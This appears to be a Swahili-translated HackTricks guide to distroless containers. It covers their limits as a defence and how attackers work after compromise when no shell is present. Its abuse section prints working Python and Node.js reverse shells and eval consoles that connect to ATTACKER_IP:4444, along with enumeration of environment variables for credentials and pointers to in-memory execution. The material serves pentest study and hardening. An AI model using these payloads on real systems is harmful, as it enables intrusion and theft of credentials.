# <span class="translation-source-anchor" id="distroless-containers"></span>Kontena za Distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Picha ya kontena ya **distroless** hujumuisha **vipengele vya chini kabisa vya wakati wa utekelezaji vinavyohitajika kuendesha programu moja mahususi**, huku ikiondoa kimakusudi zana za kawaida za usambazaji kama vile wasimamizi wa vifurushi, makasha ya amri na seti kubwa za zana za jumla za userland. Kwa kawaida, picha za distroless huwa na faili ya programu inayotekelezeka au mazingira ya wakati wa utekelezaji pekee, pamoja na maktaba zake zinazoshirikiwa, vifurushi vya vyeti na mpangilio mdogo sana wa mfumo wa faili. <sup>[[1]](#references)</sup>

Lengo si kwamba distroless ni mbinu mpya ya kutenga kernel. Distroless ni **mkakati wa usanifu wa picha**. Hubadilisha kile kinachopatikana **ndani** ya mfumo wa faili wa kontena, si jinsi kernel inavyotenga kontena. Tofauti hiyo ni muhimu, kwa sababu distroless huimarisha mazingira hasa kwa kupunguza vitu ambavyo mshambuliaji anaweza kutumia baada ya kupata uwezo wa kutekeleza msimbo. Haichukui nafasi ya namespaces, seccomp, capabilities, AppArmor, SELinux, au utaratibu mwingine wowote wa kutenga wakati wa utekelezaji.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Kwa Nini Distroless Ipo

Picha za distroless hutumiwa hasa kupunguza:

- ukubwa wa picha
- utata wa kiutendaji wa picha
- idadi ya vifurushi na faili zinazotekelezeka ambazo zinaweza kuwa na udhaifu
- idadi ya zana za baada ya uvamizi zinazopatikana kwa mshambuliaji kwa chaguo-msingi

Ndiyo maana picha za distroless ni maarufu katika usambazaji wa programu za uzalishaji. Kontena lisilo na kasha la amri, lisilo na msimamizi wa vifurushi na lenye zana chache sana za jumla kwa kawaida ni rahisi zaidi kuelewa kiutendaji na ni gumu zaidi kutumia vibaya kwa njia shirikishi baada ya kuvamiwa.

Mifano ya familia maarufu za picha za aina ya distroless ni pamoja na:

- Picha za distroless za Google <sup>[[1]](#references)</sup>
- Picha zilizoimarishwa/ndogo za Chainguard <sup>[[2]](#references)</sup>

Angalia lebo halisi ya picha unapokagua kama mzigo wa kazi una kasha la amri. [Picha za utatuzi za Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), zikiwemo lahaja za `:debug` na `:debug-nonroot`, zina kasha la amri la BusyBox. Hifadhi lahaja hizo kwa utatuzi wa matatizo, na uchague picha inayolingana isiyo ya utatuzi kwa mizigo ya kazi ya uzalishaji inayokusudiwa kufanya kazi bila kasha la amri.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Kile Ambacho Distroless Haimaanishi

Kontena ya distroless **si**:

- isiyo na root moja kwa moja
- isiyo na haki za ziada moja kwa moja
- inasomeka kiotomatiki tu
- inalindwa kiotomatiki na seccomp, AppArmor, au SELinux
- ni salama kiotomatiki dhidi ya kutoroka kutoka kwenye kontena

Bado inawezekana kuendesha picha ya distroless kwa kutumia `--privileged`, kushiriki nafasi za majina za seva pangishi, viunganishi hatari vya kufunga (bind mounts), au soketi ya runtime iliyowekwa. Katika hali hiyo, picha inaweza kuwa ndogo, lakini kontena bado linaweza kuwa hatarishi sana. Distroless hubadilisha **eneo la mashambulizi la userland**, si **mpaka wa uaminifu wa kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Sifa za Kawaida za Uendeshaji

Unapovamia kontena la distroless, jambo la kwanza unalogundua kwa kawaida ni kwamba dhana za kawaida hazitumiki tena. Huenda kusiwe na `sh`, `bash`, `ls`, `id`, wala `cat`, na wakati mwingine hata mazingira yanayotegemea libc hayafanyi kazi jinsi mbinu zako za kawaida zinavyotarajia. Hili huathiri mashambulizi na ulinzi, kwa sababu ukosefu wa zana hubadilisha utatuzi wa hitilafu, mwitikio wa matukio na shughuli za baada ya unyonyaji.

Miundo inayojitokeza mara nyingi ni:

- runtime ya programu ipo, lakini hakuna mengi mengine
- mizigo ya mashambulizi inayotegemea shell hushindwa kwa sababu hakuna shell
- amri fupi za kawaida za kuorodhesha rasilimali hushindwa kwa sababu programu saidizi hazipo
- ulinzi wa mfumo wa faili kama vile mfumo wa faili wa mizizi wa kusoma tu au `noexec` kwenye maeneo ya tmpfs yanayoweza kuandikwa mara nyingi pia huwa ipo

Mchanganyiko huo ndio kwa kawaida huwafanya watu wazungumzie “kuitumia distroless kama silaha”.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless na Shughuli za Baada ya Unyonyaji

Changamoto kuu ya mashambulizi katika mazingira ya distroless si mara zote RCE ya awali. Mara nyingi ni kinachofuata. Ikiwa mzigo wa kazi uliotumia vibaya unakupa uwezo wa kutekeleza msimbo katika runtime ya lugha kama Python, Node.js, Java au Go, huenda ukaweza kutekeleza mantiki yoyote, lakini si kupitia mtiririko wa kawaida unaotegemea shell ambao hutumika sana kwenye mifumo mingine lengwa ya Linux.

Hiyo inamaanisha kuwa shughuli za baada ya unyonyaji mara nyingi huelekea katika mojawapo ya njia tatu:

1. **Tumia runtime ya lugha iliyopo moja kwa moja** kuorodhesha mazingira, kufungua soketi, kusoma faili au kuweka mizigo ya ziada ya mashambulizi.
2. **Leta zana zako mwenyewe kwenye kumbukumbu** ikiwa mfumo wa faili ni wa kusoma tu au maeneo yanayoweza kuandikwa yamewekwa kwa `noexec`.
3. **Tumia vibaya programu bainari zilizopo tayari kwenye picha** ikiwa programu au vitegemezi vyake vinajumuisha kitu chenye manufaa yasiyotarajiwa.

## <span class="translation-source-anchor" id="abuse"></span>Matumizi Mabaya

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Orodhesha Mazingira ya Uendeshaji Uliyonayo Tayari

Katika kontena nyingi za distroless hakuna shell, lakini bado kuna mazingira ya uendeshaji ya programu. Ikiwa lengo ni huduma ya Python, Python ipo. Ikiwa lengo ni Node.js, Node ipo. Mara nyingi hilo hutoa utendaji wa kutosha kuorodhesha faili, kusoma vigeu vya mazingira, kufungua reverse shell na kuandaa utekelezaji wa ndani ya kumbukumbu bila kuendesha `/bin/sh` hata mara moja.

Mfano rahisi wa kutumia Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Mfano rahisi wa kutumia Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- urejeshaji wa vigeu vya mazingira, ambavyo mara nyingi hujumuisha vitambulisho vya kuingia au sehemu za mwisho za huduma
- kuorodhesha mfumo wa faili bila kutumia `/bin/ls`
- kutambua njia zinazoweza kuandikika na siri zilizowekwa

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Mazingira ya Uendeshaji Yanayoingiliana Bila `/bin/sh`

Ikiwa picha haina `sh` au `bash`, reverse shell ya kawaida inayotegemea shell itashindwa. Katika hali hiyo, fungua kipindi shirikishi katika mazingira ya lugha iliyosakinishwa badala ya kuanzisha shell isiyopo.

Kwa mfano, payload hii ya Python huelekeza kiweko shirikishi cha Python kupitia soketi:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Njia sawia ya Node.js inaweza kutathmini JavaScript inayopokelewa kupitia soketi. Hii ni REPL ya JavaScript, si shell ya mfumo wa uendeshaji; shughuli za mfumo wa faili, michakato na mtandao lazima zitekelezwe kupitia API za Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Mifano yote miwili inahitaji muunganisho wa nje na mkalimani anayepatikana, na kila mmoja hutoa tu utendaji unaowezeshwa na mkalimani huyo.

Ikiwa picha inajumuisha `/bin/sh` bila kutarajiwa, payload za kawaida za shell zinazosaidiwa na mkalimani bado zinafaa. Zimeonyeshwa kando kwa sababu kwa kweli hazifanyi kazi bila shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Muundo wa zamani wa Python wa kitanzi cha amri pia ni muhimu wakati `/bin/sh` ipo lakini PTY shirikishi haifai. Umeachwa hapa huku utegemezi wake halisi ukiwekwa wazi: `subprocess.run(..., shell=True)` huendesha shell ya mfumo na kwa hiyo **siyo** mbinu isiyotumia shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Mfano Kamili: Kitanzi cha Amri cha Python Bila Shell

Ikiwa picha ina Python lakini haina shell kabisa, REPL ya Python ya ndani bado inaweza kusaidia kukagua mfumo wa faili, mazingira na mtandao:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Kitanzi hiki hakiendeshi `/bin/sh`. Hutathmini moja kwa moja vielezi na kauli za Python, kwa hiyo shughuli lazima zitumie API za Python badala ya amri za shell. Licha ya kizuizi hicho, bado kinaweza kutoa sehemu kubwa ya uwezo wa shell ya msingi: kuorodhesha mfumo wa faili na mazingira, kufikia data, shughuli za mtandao na kuandaa payload zaidi kupitia mazingira ya uendeshaji yaliyosakinishwa.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Utekelezaji wa Zana Ndani ya Kumbukumbu

Picha za distroless mara nyingi huunganishwa na:

- `readOnlyRootFilesystem: true`
- tmpfs inayoweza kuandikika lakini yenye `noexec`, kama vile `/dev/shm`
- ukosefu wa zana za usimamizi wa vifurushi

Mchanganyiko huo hufanya mbinu za kawaida za “kupakua programu ya binary kwenye diski na kuiendesha” zisiwe za kuaminika. Katika hali hizo, mbinu za utekelezaji kwenye kumbukumbu huwa suluhisho kuu.

Ukurasa mahususi wa mada hiyo ni:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Mbinu zinazohusika zaidi humo ni:

- `memfd_create` + `execve` kupitia mazingira ya uandishi wa hati <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Kwa huduma ya Python, Node.js au PHP, sehemu ya kuanzia inaweza kuwa hitilafu ya programu kama vile sindikizo la kiolezo, uchafuzi wa prototype au tathmini isiyo salama. Ikiwezesha kutekeleza msimbo ndani ya mchakato, mbinu ya `/proc/self/mem` inaweza kuendesha kipakiaji bila ganda la amri au faili inayoweza kutekelezwa kwenye diski. Huu bado ni utekelezaji kwa utambulisho wa mchakato wa kontena; ili kukwepa kontena, kunahitajika udhaifu tofauti katika mpaka wa mazingira ya utekelezaji au wa seva pangishi. Tazama [mbinu za read-only/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) kwa masharti ya awali.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Programu za Binary Ambazo Tayari Zimo Kwenye Picha

Baadhi ya picha za distroless bado zina programu za binary zinazohitajika kiutendaji, ambazo huwa muhimu baada ya mfumo kuathiriwa. Mfano unaoonekana mara kwa mara ni `openssl`, kwa kuwa wakati mwingine programu huihitaji kwa kazi zinazohusiana na kriptografia au TLS.

Muundo wa utafutaji wa haraka ni:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Ikiwa `openssl` ipo, huenda ikatumika kwa:

- miunganisho ya TLS inayotoka nje
- uchujaji wa data kupitia njia ya kutoka inayoruhusiwa
- kuweka data ya mzigo wa programu kwa muda kupitia mafungu yaliyosimbwa kwa kode au kwa njia fiche

Matumizi mabaya hususa hutegemea kile kilichosakinishwa, lakini wazo la jumla ni kwamba distroless haimaanishi “hakuna zana kabisa”; inamaanisha “zana chache zaidi kuliko zilizo kwenye picha ya kawaida ya usambazaji”.

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Lengo la ukaguzi huu ni kubaini iwapo picha hiyo kwa vitendo ni distroless kweli, na ni programu zipi za binary za mazingira ya utekelezaji au za usaidizi ambazo bado zinapatikana kwa matumizi baada ya uvamizi.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Mambo ya kuzingatia hapa:

- Ikiwa hakuna ganda la amri lakini mazingira ya utekelezaji kama Python au Node yapo, hatua za baada ya uvamizi zinapaswa kuelekezwa kwenye utekelezaji unaoendeshwa na mazingira hayo.
- Ikiwa mfumo wa faili wa mzizi ni wa kusomeka tu na `/dev/shm` inaweza kuandikika lakini `noexec`, mbinu za utekelezaji kwenye kumbukumbu huwa muhimu zaidi.
- Ikiwa programu saidizi kama vile `openssl`, `busybox`, au `java` zipo, zinaweza kutoa utendakazi wa kutosha kuwezesha ufikiaji zaidi.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Mipangilio Chaguomsingi ya Mazingira ya Uendeshaji

| Mtindo wa picha / jukwaa | Hali chaguomsingi | Tabia ya kawaida | Njia za kawaida za kudhoofisha mwenyewe |
| --- | --- | --- | --- |
| Picha za mtindo wa Google distroless | Nafasi ndogo ya matumizi ya mtumiaji kwa usanifu | Hakuna shell, hakuna kidhibiti cha vifurushi, ni vitegemezi vya programu/muda wa utekelezaji pekee | kuongeza tabaka za utatuzi, shell za sidecar, kunakili busybox au zana ndani |
| Picha ndogo za Chainguard | Nafasi ndogo ya matumizi ya mtumiaji kwa usanifu | Eneo dogo la vifurushi, mara nyingi huzingatia muda mmoja wa utekelezaji au huduma | kutumia `:latest-dev` au matoleo ya utatuzi, kunakili zana wakati wa ujenzi |
| Mizigo ya kazi ya Kubernetes inayotumia picha za distroless | Inategemea usanidi wa Pod | Distroless huathiri tu mazingira ya mtumiaji; hali ya usalama ya Pod bado hutegemea vipimo vya Pod na chaguo-msingi za muda wa utekelezaji | kuongeza kontena za muda za utatuzi, mount za host, mipangilio ya Pod yenye ruhusa za juu |
| Docker / Podman zinazoendesha picha za distroless | Inategemea alama za run | Mfumo mdogo wa faili, lakini usalama wa muda wa utekelezaji bado hutegemea alama na usanidi wa daemon | `--privileged`, kushiriki namespace za host, mount za soketi za muda wa utekelezaji, bind za host zinazoweza kuandikwa |

Jambo kuu ni kwamba distroless ni **sifa ya picha**, si ulinzi wa muda wa utekelezaji. Thamani yake inatokana na kupunguza vitu vinavyopatikana ndani ya mfumo wa faili baada ya kuathiriwa. Ujenzi wa hatua nyingi ni njia ya kawaida ya kuzuia zana za ujenzi zisiingie kwenye picha ya mwisho. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Kurasa Zinazohusiana

Kwa njia za kukwepa vizuizi vya mfumo wa faili na utekelezaji wa kumbukumbu zinazohitajika mara nyingi katika mazingira ya distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Kwa matumizi mabaya ya runtime ya kontena, soketi na vipachiko ambayo bado yanatumika kwa mizigo ya kazi ya distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Picha za kontena za GoogleContainerTools - Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Nyaraka za Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
